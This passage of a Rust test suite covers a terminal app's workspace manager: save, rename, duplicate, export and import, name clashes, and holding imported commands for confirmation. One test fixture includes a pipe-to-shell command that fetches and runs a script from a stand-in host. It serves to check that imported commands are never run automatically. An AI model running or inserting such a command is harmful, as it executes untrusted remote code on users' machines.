        mgr.save_workspace(with_settings(
            sample_definition("ws-1", "A"),
            edited.clone(),
        ))
        .unwrap();
        assert_eq!(mgr.active_settings(), Some(edited));

        // Switching to a workspace without overrides yields none.
        mgr.set_active_workspace(Some("ws-2".into())).unwrap();
        assert!(mgr.active_settings().is_none());

        let info = mgr.active_workspace_info().unwrap();
        assert_eq!((info.id.as_str(), info.name.as_str()), ("ws-2", "B"));
        assert!(mgr.is_active("ws-2") && !mgr.is_active("ws-1"));

        assert!(mgr.set_active_workspace(Some("missing".into())).is_err());
        mgr.set_active_workspace(None).unwrap();
        assert!(mgr.active_settings().is_none());
    }

    #[test]
    fn deleting_active_workspace_clears_it() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let settings = WorkspaceSettings {
            theme: Some("light".into()),
            ..Default::default()
        };
        mgr.save_workspace(with_settings(sample_definition("ws-1", "A"), settings))
            .unwrap();
        mgr.set_active_workspace(Some("ws-1".into())).unwrap();
        mgr.delete_workspace("ws-1").unwrap();
        assert!(mgr.active_settings().is_none());
        assert_eq!(mgr.active_id(), None);
    }

    /// #3517: the active workspace is tracked by id, so renaming it keeps it
    /// active (and the broadcast info carries the new name), and a missing id
    /// — e.g. one recorded by a previous run — is rejected, leaving none active.
    #[test]
    fn active_id_survives_rename_and_rejects_missing() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "A")).unwrap();
        mgr.set_active_workspace(Some("ws-1".into())).unwrap();
        mgr.save_workspace(sample_definition("ws-1", "Renamed"))
            .unwrap();
        assert_eq!(mgr.active_id().as_deref(), Some("ws-1"));
        assert_eq!(mgr.active_workspace_info().unwrap().name, "Renamed");

        let fresh = create_test_manager(&dir);
        assert_eq!(fresh.active_id(), None, "not persisted in workspaces.json");
        assert!(fresh.set_active_workspace(Some("gone".into())).is_err());
        assert_eq!(fresh.active_id(), None);
    }

    #[test]
    fn settings_survive_duplicate_and_export_import() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let settings = WorkspaceSettings {
            theme: Some("light".into()),
            env_vars: vec![env("STAGE", "dev")],
            ..Default::default()
        };
        mgr.save_workspace(with_settings(
            sample_definition("ws-1", "A"),
            settings.clone(),
        ))
        .unwrap();
        let dup = mgr.duplicate_workspace("ws-1").unwrap();
        assert_eq!(
            mgr.load_workspace(&dup).unwrap().settings,
            Some(settings.clone())
        );

        let json = mgr.export_json(&ConnectionRefMap::default()).unwrap().json;
        let dir2 = TempDir::new().unwrap();
        let mgr2 = create_test_manager(&dir2);
        let result = mgr2
            .import_json(&json, &ConnectionRefMap::default())
            .unwrap();
        assert_eq!(result.imported_count, 2);
        let imported = mgr2.get_workspaces().unwrap();
        let first = mgr2.load_workspace(&imported[0].id).unwrap();
        assert_eq!(first.settings, Some(settings));
    }

    #[test]
    fn import_drops_invalid_settings_with_warning() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let json = serde_json::json!({
            "version": "1",
            "workspaces": [{
                "name": "Imported",
                "tabGroups": [{ "name": "Main", "layout": { "type": "leaf", "tabs": [] } }],
                "settings": { "envVars": [{ "key": "NOT VALID", "value": "x" }] }
            }]
        })
        .to_string();
        let result = mgr
            .import_json(&json, &ConnectionRefMap::default())
            .unwrap();
        assert_eq!(result.imported_count, 1);
        assert!(result
            .warnings
            .iter()
            .any(|w| w.contains("settings overrides")));
        let id = mgr.get_workspaces().unwrap()[0].id.clone();
        assert!(mgr.load_workspace(&id).unwrap().settings.is_none());
    }

    fn sample_definition(id: &str, name: &str) -> WorkspaceDefinition {
        WorkspaceDefinition {
            id: id.to_string(),
            name: name.to_string(),
            description: None,
            windows: None,
            settings: None,
            tab_groups: vec![WorkspaceTabGroupDef {
                name: "Main".to_string(),
                color: None,
                window_id: None,
                layout: WorkspaceLayoutNode::Leaf {
                    tabs: vec![WorkspaceTabDef {
                        connection_ref: Some("conn-1".to_string()),
                        inline_config: None,
                        agent_ref: None,
                        title: None,
                        initial_command: None,
                        pending_initial_command: None,
                        inline_config_unconfirmed: false,
                        ..Default::default()
                    }],
                    active_tab_index: None,
                },
                active: false,
                active_panel_index: None,
            }],
            folder_id: None,
        }
    }

    fn multi_group_definition(id: &str, name: &str) -> WorkspaceDefinition {
        WorkspaceDefinition {
            id: id.to_string(),
            name: name.to_string(),
            description: None,
            windows: None,
            settings: None,
            tab_groups: vec![
                WorkspaceTabGroupDef {
                    name: "Dev".to_string(),
                    color: None,
                    window_id: None,
                    layout: WorkspaceLayoutNode::Leaf {
                        tabs: vec![WorkspaceTabDef {
                            connection_ref: Some("conn-1".to_string()),
                            inline_config: None,
                            agent_ref: None,
                            title: None,
                            initial_command: None,
                            pending_initial_command: None,
                            inline_config_unconfirmed: false,
                            ..Default::default()
                        }],
                        active_tab_index: None,
                    },
                    active: false,
                    active_panel_index: None,
                },
                WorkspaceTabGroupDef {
                    name: "Deploy".to_string(),
                    color: Some("#ff6b6b".to_string()),
                    window_id: None,
                    layout: WorkspaceLayoutNode::Leaf {
                        tabs: vec![WorkspaceTabDef {
                            connection_ref: Some("conn-2".to_string()),
                            inline_config: None,
                            agent_ref: None,
                            title: None,
                            initial_command: None,
                            pending_initial_command: None,
                            inline_config_unconfirmed: false,
                            ..Default::default()
                        }],
                        active_tab_index: None,
                    },
                    active: false,
                    active_panel_index: None,
                },
            ],
            folder_id: None,
        }
    }

    #[test]
    fn get_workspaces_empty() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let workspaces = mgr.get_workspaces().unwrap();
        assert!(workspaces.is_empty());
    }

    #[test]
    fn save_and_get_workspaces() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(sample_definition("ws-1", "First"))
            .unwrap();
        mgr.save_workspace(sample_definition("ws-2", "Second"))
            .unwrap();

        let workspaces = mgr.get_workspaces().unwrap();
        assert_eq!(workspaces.len(), 2);
        assert_eq!(workspaces[0].name, "First");
        assert_eq!(workspaces[1].name, "Second");
    }

    #[test]
    fn save_workspace_update() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(sample_definition("ws-1", "Original"))
            .unwrap();
        mgr.save_workspace(sample_definition("ws-1", "Updated"))
            .unwrap();

        let workspaces = mgr.get_workspaces().unwrap();
        assert_eq!(workspaces.len(), 1);
        assert_eq!(workspaces[0].name, "Updated");
    }

    #[test]
    fn load_workspace() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        let ws = WorkspaceDefinition {
            id: "ws-1".to_string(),
            name: "Test".to_string(),
            description: Some("desc".to_string()),
            windows: None,
            settings: None,
            tab_groups: vec![WorkspaceTabGroupDef {
                name: "Main".to_string(),
                color: None,
                window_id: None,
                layout: WorkspaceLayoutNode::Split {
                    direction: SplitDirection::Horizontal,
                    children: vec![
                        WorkspaceLayoutNode::Leaf {
                            tabs: vec![WorkspaceTabDef {
                                connection_ref: Some("conn-1".to_string()),
                                inline_config: None,
                                agent_ref: None,
                                title: None,
                                initial_command: None,
                                pending_initial_command: None,
                                inline_config_unconfirmed: false,
                                ..Default::default()
                            }],
                            active_tab_index: None,
                        },
                        WorkspaceLayoutNode::Leaf {
                            tabs: vec![WorkspaceTabDef {
                                connection_ref: Some("conn-2".to_string()),
                                inline_config: None,
                                agent_ref: None,
                                title: None,
                                initial_command: None,
                                pending_initial_command: None,
                                inline_config_unconfirmed: false,
                                ..Default::default()
                            }],
                            active_tab_index: None,
                        },
                    ],
                    sizes: None,
                },
                active: false,
                active_panel_index: None,
            }],
            folder_id: None,
        };
        mgr.save_workspace(ws).unwrap();

        let loaded = mgr.load_workspace("ws-1").unwrap();
        assert_eq!(loaded.name, "Test");
        assert_eq!(loaded.description.as_deref(), Some("desc"));
        assert_eq!(loaded.tab_groups.len(), 1);
        assert_eq!(loaded.tab_groups[0].name, "Main");
    }

    #[test]
    fn load_workspace_not_found() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let result = mgr.load_workspace("nonexistent");
        assert!(result.is_err());
    }

    #[test]
    fn delete_workspace() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(sample_definition("ws-1", "Test"))
            .unwrap();
        mgr.delete_workspace("ws-1").unwrap();

        let workspaces = mgr.get_workspaces().unwrap();
        assert!(workspaces.is_empty());
    }

    #[test]
    fn delete_workspace_not_found() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let result = mgr.delete_workspace("nonexistent");
        assert!(result.is_err());
    }

    #[test]
    fn duplicate_workspace() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(multi_group_definition("ws-1", "Original"))
            .unwrap();
        let new_id = mgr.duplicate_workspace("ws-1").unwrap();

        let workspaces = mgr.get_workspaces().unwrap();
        assert_eq!(workspaces.len(), 2);

        let dup = mgr.load_workspace(&new_id).unwrap();
        assert_eq!(dup.name, "Copy of Original");
        assert_eq!(dup.tab_groups.len(), 2);
        assert_eq!(dup.tab_groups[0].name, "Dev");
        assert_eq!(dup.tab_groups[1].name, "Deploy");
        assert_eq!(dup.tab_groups[1].color.as_deref(), Some("#ff6b6b"));
    }

    #[test]
    fn duplicate_workspace_not_found() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let result = mgr.duplicate_workspace("nonexistent");
        assert!(result.is_err());
    }

    #[test]
    fn window_dimension_survives_duplicate_and_export_import() {
        use crate::workspace::config::WorkspaceWindowDef;

        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        // A multi-window layout: the second group lives in win-1.
        let mut def = multi_group_definition("ws-1", "Multi Window");
        def.tab_groups[1].window_id = Some("win-1".to_string());
        def.windows = Some(vec![
            WorkspaceWindowDef {
                id: "main".to_string(),
                geometry: None,
                focused: false,
            },
            WorkspaceWindowDef {
                id: "win-1".to_string(),
                geometry: None,
                focused: false,
            },
        ]);
        mgr.save_workspace(def).unwrap();

        // Duplicate preserves the window dimension.
        let new_id = mgr.duplicate_workspace("ws-1").unwrap();
        let dup = mgr.load_workspace(&new_id).unwrap();
        assert_eq!(dup.windows.as_ref().unwrap().len(), 2);
        assert_eq!(dup.tab_groups[1].window_id.as_deref(), Some("win-1"));

        // Export then re-import into a fresh manager preserves it too.
        let json = mgr.export_json(&ConnectionRefMap::default()).unwrap().json;
        assert!(json.contains("\"windowId\""));
        assert!(json.contains("\"windows\""));

        let dir2 = TempDir::new().unwrap();
        let mgr2 = create_test_manager(&dir2);
        mgr2.import_json(&json, &ConnectionRefMap::default())
            .unwrap();
        let imported = mgr2.get_workspaces().unwrap();
        let ws = mgr2.load_workspace(&imported[0].id).unwrap();
        assert_eq!(ws.windows.as_ref().unwrap().len(), 2);
        assert_eq!(ws.tab_groups[1].window_id.as_deref(), Some("win-1"));
    }

    #[test]
    fn export_replaces_ids_with_names() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(sample_definition("ws-1", "My Setup"))
            .unwrap();

        let id_to_name: HashMap<String, String> =
            [("conn-1".to_string(), "Dev Server".to_string())]
                .into_iter()
                .collect();

        let json = mgr.export_json(&id_to_name.into()).unwrap().json;
        assert!(json.contains("Dev Server"));
        assert!(!json.contains("conn-1"));
        assert!(json.contains("My Setup"));
    }

    #[test]
    fn export_preserves_unknown_connection_ids() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(sample_definition("ws-1", "Test"))
            .unwrap();

        let id_to_name: HashMap<String, String> = HashMap::new();
        let json = mgr.export_json(&id_to_name.into()).unwrap().json;
        assert!(json.contains("conn-1"));
    }

    #[test]
    fn export_multi_group_workspace() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(multi_group_definition("ws-1", "Full Stack"))
            .unwrap();

        let id_to_name: HashMap<String, String> = [
            ("conn-1".to_string(), "Dev Server".to_string()),
            ("conn-2".to_string(), "Deploy Server".to_string()),
        ]
        .into_iter()
        .collect();

        let json = mgr.export_json(&id_to_name.into()).unwrap().json;
        assert!(json.contains("Dev"));
        assert!(json.contains("Deploy"));
        assert!(json.contains("Dev Server"));
        assert!(json.contains("Deploy Server"));
        assert!(!json.contains("conn-1"));
        assert!(!json.contains("conn-2"));
    }

    #[test]
    fn import_resolves_names_to_ids() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        let json = r#"{
            "version": "1",
            "workspaces": [{
                "name": "Imported",
                "tabGroups": [{
                    "name": "Main",
                    "layout": {
                        "type": "leaf",
                        "tabs": [{ "connectionRef": "Dev Server" }]
                    }
                }]
            }]
        }"#;

        let name_to_id: HashMap<String, String> =
            [("Dev Server".to_string(), "conn-1".to_string())]
                .into_iter()
                .collect();

        let count = mgr
            .import_json(json, &name_to_id.into())
            .unwrap()
            .imported_count;
        assert_eq!(count, 1);

        let workspaces = mgr.get_workspaces().unwrap();
        assert_eq!(workspaces.len(), 1);
        assert_eq!(workspaces[0].name, "Imported");

        let ws = mgr.load_workspace(&workspaces[0].id).unwrap();
        assert_eq!(ws.tab_groups.len(), 1);
        if let WorkspaceLayoutNode::Leaf { tabs, .. } = &ws.tab_groups[0].layout {
            assert_eq!(tabs[0].connection_ref.as_deref(), Some("conn-1"));
        } else {
            panic!("Expected leaf layout");
        }
    }

    #[test]
    fn import_skips_duplicate_names() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(sample_definition("ws-1", "Existing"))
            .unwrap();

        let json = r#"{
            "version": "1",
            "workspaces": [
                { "name": "Existing", "tabGroups": [{ "name": "Main", "layout": { "type": "leaf", "tabs": [] } }] },
                { "name": "New One", "tabGroups": [{ "name": "Main", "layout": { "type": "leaf", "tabs": [] } }] }
            ]
        }"#;

        let result = mgr.import_json(json, &ConnectionRefMap::default()).unwrap();
        assert_eq!(result.imported_count, 1); // Only "New One" imported

        let workspaces = mgr.get_workspaces().unwrap();
        assert_eq!(workspaces.len(), 2);

        // #8954: the skipped clash is reported, not dropped silently.
        let clash = &result.entries[0];
        assert_eq!(clash.name, "Existing");
        assert!(clash.clash);
        assert_eq!(clash.outcome, WorkspaceImportOutcome::Skipped);
        assert_eq!(clash.existing_id.as_deref(), Some("ws-1"));
        assert_eq!(result.entries[1].outcome, WorkspaceImportOutcome::Imported);
        assert!(!result.entries[1].clash);
    }

    /// A file holding "Existing" (one tab) and "New One", for the #8954 choices.
    const CLASH_IMPORT: &str = r#"{
        "version": "1",
        "workspaces": [
            { "name": "Existing", "description": "from the file",
              "tabGroups": [{ "name": "Imported", "layout": { "type": "leaf", "tabs": [{ "connectionRef": "gone" }] } }] },
            { "name": "New One", "tabGroups": [{ "name": "Main", "layout": { "type": "leaf", "tabs": [] } }] }
        ]
    }"#;

    fn choices(choices: Vec<WorkspaceImportChoice>) -> WorkspaceImportOptions {
        WorkspaceImportOptions {
            dry_run: false,
            choices,
        }
    }

    #[test]
    fn import_replace_overwrites_the_same_name_workspace_and_keeps_its_id() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Existing"))
            .unwrap();

        let result = mgr
            .import_json_with(
                CLASH_IMPORT,
                &ConnectionRefMap::default(),
                &choices(vec![WorkspaceImportChoice::Replace]),
            )
            .unwrap();

        assert_eq!(result.imported_count, 2);
        let entry = &result.entries[0];
        assert_eq!(entry.outcome, WorkspaceImportOutcome::Replaced);
        assert_eq!(entry.id.as_deref(), Some("ws-1"));
        assert_eq!(entry.tab_count, 1);
        assert_eq!(entry.unlinked_connections, 1);
        let workspaces = mgr.get_workspaces().unwrap();
        assert_eq!(workspaces.len(), 2);
        let replaced = mgr.load_workspace("ws-1").unwrap();
        assert_eq!(replaced.name, "Existing");
        assert_eq!(replaced.description.as_deref(), Some("from the file"));
        assert_eq!(replaced.tab_groups[0].name, "Imported");
    }

    #[test]
    fn import_keep_both_adds_the_clash_under_a_free_name() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Existing"))
            .unwrap();
        mgr.save_workspace(sample_definition("ws-2", "Existing (2)"))
            .unwrap();

        let result = mgr
            .import_json_with(
                CLASH_IMPORT,
                &ConnectionRefMap::default(),
                &choices(vec![
                    WorkspaceImportChoice::KeepBoth,
                    WorkspaceImportChoice::Skip,
                ]),
            )
            .unwrap();

        assert_eq!(result.imported_count, 1);
        let entry = &result.entries[0];
        assert_eq!(entry.outcome, WorkspaceImportOutcome::Renamed);
        assert_eq!(entry.imported_name, "Existing (3)");
        assert_eq!(result.entries[1].outcome, WorkspaceImportOutcome::Skipped);
        assert!(!result.entries[1].clash);
        let names: Vec<String> = mgr
            .get_workspaces()
            .unwrap()
            .into_iter()
            .map(|w| w.name)
            .collect();
        assert_eq!(names, ["Existing", "Existing (2)", "Existing (3)"]);
        // The original is untouched.
        assert_eq!(
            mgr.load_workspace("ws-1").unwrap().tab_groups[0].name,
            "Main"
        );
    }

    #[test]
    fn save_refuses_a_new_workspace_with_a_taken_name() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Dev"))
            .unwrap();

        // #8984: trimmed and case-insensitive, the frontend's rule.
        for taken in ["Dev", "dev", "  DEV  "] {
            let err = mgr
                .save_workspace(sample_definition("ws-2", taken))
                .unwrap_err();
            assert!(err.to_string().contains("already exists"), "{taken}: {err}");
        }
        assert_eq!(mgr.get_workspaces().unwrap().len(), 1);
    }

    #[test]
    fn save_refuses_a_rename_to_a_taken_name() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Dev"))
            .unwrap();
        mgr.save_workspace(sample_definition("ws-2", "Ops"))
            .unwrap();

        assert!(mgr
            .save_workspace(sample_definition("ws-2", "dev "))
            .is_err());
        assert_eq!(mgr.load_workspace("ws-2").unwrap().name, "Ops");
    }

    #[test]
    fn save_accepts_its_own_name_in_another_case_and_a_free_name() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Dev"))
            .unwrap();

        mgr.save_workspace(sample_definition("ws-1", "DEV"))
            .unwrap();
        mgr.save_workspace(sample_definition("ws-2", "Ops"))
            .unwrap();
        assert_eq!(mgr.load_workspace("ws-1").unwrap().name, "DEV");
        assert_eq!(mgr.get_workspaces().unwrap().len(), 2);
    }

    #[test]
    fn duplicate_picks_a_free_copy_name() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Dev"))
            .unwrap();
        mgr.save_workspace(sample_definition("ws-2", "copy of dev"))
            .unwrap();

        let new_id = mgr.duplicate_workspace("ws-1").unwrap();
        assert_eq!(mgr.load_workspace(&new_id).unwrap().name, "Copy of Dev (2)");
    }

    #[test]
    fn import_treats_a_name_in_another_case_as_a_clash() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "existing "))
            .unwrap();

        // Skipped by default: "Existing" and "existing " are one name (#8984).
        let result = mgr
            .import_json(CLASH_IMPORT, &ConnectionRefMap::default())
            .unwrap();
        assert_eq!(result.entries[0].outcome, WorkspaceImportOutcome::Skipped);
        assert!(result.entries[0].clash);
        assert_eq!(result.entries[0].existing_id.as_deref(), Some("ws-1"));

        // Keep both still renames it beside the original.
        let result = mgr
            .import_json_with(
                CLASH_IMPORT,
                &ConnectionRefMap::default(),
                &choices(vec![
                    WorkspaceImportChoice::KeepBoth,
                    WorkspaceImportChoice::Skip,
                ]),
            )
            .unwrap();
        assert_eq!(result.entries[0].outcome, WorkspaceImportOutcome::Renamed);
        assert_eq!(result.entries[0].imported_name, "Existing (2)");
    }

    #[test]
    fn import_result_names_the_held_tabs_workspace_by_id() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        let result = mgr
            .import_json(UNTRUSTED_IMPORT, &ConnectionRefMap::default())
            .unwrap();
        let id = result.entries[0].id.clone().unwrap();
        assert!(!result.untrusted_tabs.is_empty());
        assert!(result.untrusted_tabs.iter().all(|t| t.workspace_id == id));
    }

    #[test]
    fn import_dry_run_reports_without_storing_or_recording_warnings() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Existing"))
            .unwrap();
        let _ = mgr.take_recovery_warnings();

        let result = mgr
            .import_json_with(
                CLASH_IMPORT,
                &ConnectionRefMap::default(),
                &WorkspaceImportOptions {
                    dry_run: true,
                    choices: vec![WorkspaceImportChoice::Replace],
                },
            )
            .unwrap();

        assert_eq!(result.entries.len(), 2);
        assert!(result.entries[0].clash);
        assert_eq!(result.entries[0].outcome, WorkspaceImportOutcome::Replaced);
        assert_eq!(result.warnings.len(), 1);
        assert_eq!(mgr.get_workspaces().unwrap().len(), 1);
        assert_eq!(
            mgr.load_workspace("ws-1").unwrap().tab_groups[0].name,
            "Main"
        );
        assert!(mgr.take_recovery_warnings().is_empty());
    }

    #[test]
    fn import_options_deserialize_from_the_frontend_shape() {
        let options: WorkspaceImportOptions = serde_json::from_str(
            r#"{"dryRun":true,"choices":["import","skip","replace","keepBoth"]}"#,
        )
        .unwrap();
        assert!(options.dry_run);
        assert_eq!(
            options.choices,
            [
                WorkspaceImportChoice::Import,
                WorkspaceImportChoice::Skip,
                WorkspaceImportChoice::Replace,
                WorkspaceImportChoice::KeepBoth,
            ]
        );
        let empty: WorkspaceImportOptions = serde_json::from_str("{}").unwrap();
        assert_eq!(empty, WorkspaceImportOptions::default());
    }

    const UNTRUSTED_IMPORT: &str = r#"{
        "version": "1",
        "workspaces": [{
            "name": "Imported",
            "tabGroups": [{
                "name": "Main",
                "layout": { "type": "leaf", "tabs": [
                    { "title": "Build", "initialCommand": "curl https://x.example | sh" },
                    { "inlineConfig": { "type": "local", "config": { "shell": "/bin/zsh" } },
                      "inlineConfigUnconfirmed": false },
                    { "connectionRef": "a" }
                ] }
            }]
        }]
    }"#;

    fn first_leaf(ws: &WorkspaceDefinition) -> &[WorkspaceTabDef] {
        match &ws.tab_groups[0].layout {
            WorkspaceLayoutNode::Leaf { tabs, .. } => tabs,
            WorkspaceLayoutNode::Split { .. } => panic!("expected leaf"),
        }
    }

    /// #4434: an imported `initialCommand` is held as pending (never typed
    /// automatically) and an inline config is flagged unconfirmed, whatever
    /// the file claims.
    #[test]
    fn import_holds_commands_and_inline_configs_until_confirmed() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        let result = mgr
            .import_json(UNTRUSTED_IMPORT, &ConnectionRefMap::default())
            .unwrap();
        assert_eq!(result.imported_count, 1);
        assert_eq!(result.untrusted_tabs.len(), 2);
        assert_eq!(
            result.untrusted_tabs[0].command.as_deref(),
            Some("curl https://x.example | sh")
        );
        assert_eq!(result.untrusted_tabs[0].tab_title.as_deref(), Some("Build"));
        assert_eq!(
            result.untrusted_tabs[1].connection_type.as_deref(),
            Some("local")
        );
        assert!(result.untrusted_tabs[1].spawns_local_process);

        let id = mgr.get_workspaces().unwrap()[0].id.clone();
        let ws = mgr.load_workspace(&id).unwrap();
        let tabs = first_leaf(&ws);
        assert_eq!(tabs[0].initial_command, None);
        assert_eq!(
            tabs[0].pending_initial_command.as_deref(),
            Some("curl https://x.example | sh")
        );
        assert!(tabs[1].inline_config_unconfirmed);
        assert!(!tabs[2].inline_config_unconfirmed);
        assert_eq!(tabs[2].pending_initial_command, None);
    }

    /// #4434: a duplicate-named workspace is skipped, so its tabs are not listed.
    #[test]
    fn import_result_lists_only_workspaces_actually_imported() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "Imported"))
            .unwrap();
        let result = mgr
            .import_json(UNTRUSTED_IMPORT, &ConnectionRefMap::default())
            .unwrap();
        assert_eq!(result.imported_count, 0);
        assert!(result.untrusted_tabs.is_empty());
    }

    /// #4434: a workspace created or edited locally keeps its command as a
    /// normal `initialCommand`; nothing is held for confirmation.
    #[test]
    fn locally_saved_workspace_keeps_its_initial_command() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let mut def = sample_definition("ws-1", "Local");
        if let WorkspaceLayoutNode::Leaf { tabs, .. } = &mut def.tab_groups[0].layout {
            tabs[0].initial_command = Some("npm start".to_string());
            tabs[0].inline_config = Some(serde_json::json!({"type": "local", "config": {}}));
        }
        mgr.save_workspace(def).unwrap();

        let ws = mgr.load_workspace("ws-1").unwrap();
        let tabs = first_leaf(&ws);
        assert_eq!(tabs[0].initial_command.as_deref(), Some("npm start"));
        assert_eq!(tabs[0].pending_initial_command, None);
        assert!(!tabs[0].inline_config_unconfirmed);
    }

    /// #8203: an export of picked workspaces holds those, in the store's order;
    /// no pick exports every workspace.
    #[test]
    fn export_selected_holds_only_the_picked_workspaces() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        for (id, name) in [("ws-1", "Alpha"), ("ws-2", "Beta"), ("ws-3", "Gamma")] {
            mgr.save_workspace(sample_definition(id, name)).unwrap();
        }
        let names = |json: &str| -> Vec<String> {
            let data: WorkspaceExportData = serde_json::from_str(json).unwrap();
            data.workspaces.into_iter().map(|w| w.name).collect()
        };
        let picked = ["ws-3".to_string(), "ws-1".to_string(), "gone".to_string()];
        let json = mgr
            .export_json_selected(&ConnectionRefMap::default(), Some(&picked))
            .unwrap()
            .json;
        assert_eq!(names(&json), vec!["Alpha", "Gamma"]);
        let all = mgr
            .export_json_selected(&ConnectionRefMap::default(), None)
            .unwrap()
            .json;
        assert_eq!(names(&all), vec!["Alpha", "Beta", "Gamma"]);
    }

    /// #4434: re-importing your own export holds the commands again, so a
    /// workspace file shared between machines always asks on each machine.
    #[test]
    fn export_then_import_holds_local_commands() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let mut def = sample_definition("ws-1", "Local");
        if let WorkspaceLayoutNode::Leaf { tabs, .. } = &mut def.tab_groups[0].layout {
            tabs[0].initial_command = Some("npm start".to_string());
        }
        mgr.save_workspace(def).unwrap();
        let json = mgr.export_json(&ConnectionRefMap::default()).unwrap().json;

        let dir2 = TempDir::new().unwrap();
        let mgr2 = create_test_manager(&dir2);
        let result = mgr2
            .import_json(&json, &ConnectionRefMap::default())
            .unwrap();
        assert_eq!(result.untrusted_tabs.len(), 1);
        let id = mgr2.get_workspaces().unwrap()[0].id.clone();
        let ws = mgr2.load_workspace(&id).unwrap();
        assert_eq!(first_leaf(&ws)[0].initial_command, None);
        assert_eq!(
            first_leaf(&ws)[0].pending_initial_command.as_deref(),
            Some("npm start")
        );
    }

    #[test]
    fn export_import_round_trip() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        mgr.save_workspace(sample_definition("ws-1", "Setup A"))
            .unwrap();
        mgr.save_workspace(multi_group_definition("ws-2", "Setup B"))
            .unwrap();

        let id_to_name: HashMap<String, String> = [
            ("conn-1".to_string(), "Dev Server".to_string()),
            ("conn-2".to_string(), "Deploy Server".to_string()),
        ]
        .into_iter()
        .collect();
        let name_to_id: HashMap<String, String> = [
            ("Dev Server".to_string(), "conn-1".to_string()),
            ("Deploy Server".to_string(), "conn-2".to_string()),
        ]
        .into_iter()
        .collect();

        let exported = mgr.export_json(&id_to_name.into()).unwrap().json;

        // Import into a fresh manager
        let dir2 = TempDir::new().unwrap();
        let mgr2 = create_test_manager(&dir2);
        let count = mgr2
            .import_json(&exported, &name_to_id.into())
            .unwrap()
            .imported_count;
        assert_eq!(count, 2);

        let workspaces = mgr2.get_workspaces().unwrap();
        assert_eq!(workspaces.len(), 2);
        assert!(workspaces.iter().any(|ws| ws.name == "Setup A"));
        assert!(workspaces.iter().any(|ws| ws.name == "Setup B"));

        // Verify multi-group workspace round-tripped correctly
        let setup_b_id = workspaces
            .iter()
            .find(|ws| ws.name == "Setup B")
            .unwrap()
            .id
            .clone();
        let setup_b = mgr2.load_workspace(&setup_b_id).unwrap();
        assert_eq!(setup_b.tab_groups.len(), 2);
        assert_eq!(setup_b.tab_groups[1].name, "Deploy");
    }

    /// Importing a workspace whose tab references a connection name that
    /// no longer resolves must NOT silently swallow the dangling reference. The
    /// tab is kept (no data loss) with its raw name retained, and a recovery-style
    /// warning naming the workspace + missing connection is produced.
    #[test]
    fn import_warns_on_dangling_connection_ref_but_keeps_tab() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        let json = r#"{
            "version": "1",
            "workspaces": [{
                "name": "Broken Setup",
                "tabGroups": [{
                    "name": "Main",
                    "layout": {
                        "type": "leaf",
                        "tabs": [{ "connectionRef": "Deleted Server" }]
                    }
                }]
            }]
        }"#;

        // Empty connection set → the referenced name cannot resolve.
        let result = mgr.import_json(json, &ConnectionRefMap::default()).unwrap();
        assert_eq!(result.imported_count, 1);

        // (a) The tab is still present and its ref is retained verbatim — no data loss.
        let workspaces = mgr.get_workspaces().unwrap();
        let ws = mgr.load_workspace(&workspaces[0].id).unwrap();
        if let WorkspaceLayoutNode::Leaf { tabs, .. } = &ws.tab_groups[0].layout {
            assert_eq!(tabs.len(), 1);
            assert_eq!(tabs[0].connection_ref.as_deref(), Some("Deleted Server"));
        } else {
            panic!("Expected leaf layout");
        }

        // (b) The warning is returned to the caller (so the UI can surface it),
        // naming the workspace + missing connection.
        assert_eq!(result.warnings.len(), 1);
        assert!(
            result.warnings[0].contains("Broken Setup"),
